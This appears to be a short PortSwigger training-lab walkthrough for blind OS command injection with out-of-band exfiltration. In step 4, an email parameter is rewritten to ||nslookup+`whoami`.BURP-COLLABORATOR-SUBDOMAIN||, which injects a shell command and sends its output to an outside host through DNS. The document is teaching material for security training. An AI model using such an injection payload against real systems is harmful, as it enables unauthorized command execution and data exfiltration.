1. Use Burp Suite Professional to intercept and modify the request that submits feedback.
2. Go to the [Collaborator](https://portswigger.net/burp/documentation/desktop/tools/collaborator) tab.
3. Click "Copy to clipboard" to copy a unique Burp Collaborator payload to your clipboard.
4. Modify the `email` parameter, changing it to something like the following, but insert your Burp Collaborator subdomain where indicated:
    
    ``email=||nslookup+`whoami`.BURP-COLLABORATOR-SUBDOMAIN||``
5. Go back to the Collaborator tab, and click "Poll now". You should see some DNS interactions that were initiated by the application as the result of your payload. If you don't see any interactions listed, wait a few seconds and try again, since the server-side command is executed asynchronously.
6. Observe that the output from your command appears in the subdomain of the interaction, and you can view this within the Collaborator tab. The full domain name that was looked up is shown in the Description tab for the interaction.
7. To complete the lab, enter the name of the current user.